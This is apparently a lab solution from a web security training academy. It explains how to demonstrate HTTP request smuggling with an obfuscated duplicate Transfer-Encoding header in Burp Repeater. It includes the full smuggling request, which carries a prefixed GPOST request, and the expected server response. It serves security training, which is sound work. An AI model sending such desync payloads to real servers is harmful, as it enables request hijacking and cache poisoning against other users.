In Burp Suite, go to the Repeater menu and ensure that the "Update Content-Length" option is unchecked.

Using Burp Repeater, issue the following request twice:

```
POST / HTTP/1.1 
Host: YOUR-LAB-ID.web-security-academy.net 
Content-Type: application/x-www-form-urlencoded 
Content-length: 4 
Transfer-Encoding: chunked 
Transfer-encoding: cow 

5c 
GPOST / HTTP/1.1 
Content-Type: application/x-www-form-urlencoded 
Content-Length: 15 

x=1 
0
```

#### Note

You need to include the trailing sequence `\r\n\r\n` following the final `0`.

The second response should say: `Unrecognized method GPOST`.